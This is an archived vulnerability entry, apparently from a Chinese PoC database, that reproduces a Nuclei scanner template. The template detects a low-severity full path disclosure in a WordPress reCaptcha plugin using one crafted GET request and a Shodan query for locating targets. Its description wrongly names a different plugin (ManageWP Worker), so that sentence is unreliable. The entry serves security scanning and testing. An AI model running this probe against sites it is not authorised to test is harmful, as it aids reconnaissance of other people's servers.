---
title: 'wp-googlecaptcha-fpd: WordPress Plugin reCaptcha by BestWebSoft (google-captcha) - Full Path Disclosure'
cve: ''
severity: 低危
type: ''
vendor: wordpress
product: wp-googlecaptcha-fpd
published: '2026-01-08'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-googlecaptcha-fpd.yaml
biupoc_url: https://poc.biu.life/ti/a_iAaTcX6qGl6BAoU6EBcX4UN3WGL962OtgW1dQDaZS9k_xezhlACZEdTvdHafRun6yxt3jrq31idDVzLU3xt54-C0CZ4Gtii9T3U3oI5UA-FeXw4UwEF1weorrdQOLPX1GhhPktwvTZr0LKh_Y
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-googlecaptcha-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-recaptcha-by-bestwebsoft-google-captcha-full-path-disclosure-scanner
---

# wp-googlecaptcha-fpd: WordPress Plugin reCaptcha by BestWebSoft (google-captcha) - Full Path Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/a_iAaTcX6qGl6BAoU6EBcX4UN3WGL962OtgW1dQDaZS9k_xezhlACZEdTvdHafRun6yxt3jrq31idDVzLU3xt54-C0CZ4Gtii9T3U3oI5UA-FeXw4UwEF1weorrdQOLPX1GhhPktwvTZr0LKh_Y) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：wp-googlecaptcha-fpd
- **收录日期**：2026-01-08
- **PoC 状态**：Public

## 描述

WordPress ManageWP Worker plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.

## PoC

```yaml
id: wp-googlecaptcha-fpd

info:
  name: WordPress Plugin reCaptcha by BestWebSoft (google-captcha) - Full Path Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    WordPress ManageWP Worker plugin files are publicly accessible without ABSPATH protection, exposing sensitive server path information through PHP error messages when accessed directly.
  reference:
    - https://wordpress.org/plugins/google-captcha/
  metadata:
    max-request: 1
    verified: true
    shodan-query: html:"/plugins/google-captcha"
  tags: debug,wordpress,fpd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/google-captcha/includes/captcha-for-formidable.php"

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains(body, "/plugins/google-captcha")'
          - 'contains_all(body, "Fatal error", "Uncaught Error:")'
        condition: and
# digest: 4a0a00473045022100de7654d9299006d419944607bb74c5548fb47422db131ffce2acc28777d50aec022077c2d6b2f4c908f51a66ae70b3d8dc18aed207830e5ae58a4e95e2109fdaf5ac:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_wp-googlecaptcha-fpd-wordpress-plugin-recaptcha-by-bestwebsoft-google-captcha-full-path-di.yaml`](../../pocs/2026/2026_wp-googlecaptcha-fpd-wordpress-plugin-recaptcha-by-bestwebsoft-google-captcha-full-path-di.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-googlecaptcha-fpd.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/misconfiguration/wordpress/wp-googlecaptcha-fpd.yaml
- https://s4e.io/tools/wordpress-plugin-recaptcha-by-bestwebsoft-google-captcha-full-path-disclosure-scanner
